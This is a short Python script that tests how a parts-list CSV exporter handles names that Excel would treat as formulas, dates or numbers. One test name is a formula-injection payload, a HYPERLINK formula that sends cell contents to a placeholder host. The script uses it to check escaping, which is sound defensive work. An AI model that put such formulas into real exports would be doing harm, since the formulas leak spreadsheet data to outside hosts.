"""0668 H: task 0568 – what the parts list writes for names Excel reads as formulas, dates or numbers.
Run: ~/venv/bin/python tasks/0668/H_outputs/csv_cells.py"""
import os, sys
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", "..")))
from fresing_render.core import parts_list as PL

names = ['=HYPERLINK("http://example.invalid/?x="&A3,"Bolt")', "-M12 nut", "+5 V sensor", "@frame", "3-1",
         "1/4 bolt", "00123", 'Plate "A", 10 mm', "Bügel ø20"]
rs = PL.rows([PL.Part(n, "machine.stp", mass=1.5, source=PL.ESTIMATE) for n in names])
for sep in (",", ";"):
    txt = PL.text(rs, project="Demo", sep=sep)
    print(f"--- separator {sep!r}")
    for line in txt.splitlines()[2:2 + len(names)]:
        print(line)
